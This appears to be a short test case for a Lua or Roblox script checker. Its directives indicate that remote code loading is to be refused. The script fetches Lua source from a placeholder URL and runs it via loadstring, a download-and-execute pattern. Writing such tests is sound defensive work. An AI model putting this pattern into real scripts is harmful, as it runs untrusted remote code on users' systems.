--! mode run
--! refuse remote_code
--! warn network
local HttpService = game:GetService("HttpService")
local src = HttpService:GetAsync("https://code.example.com/x.lua")
loadstring(src)()
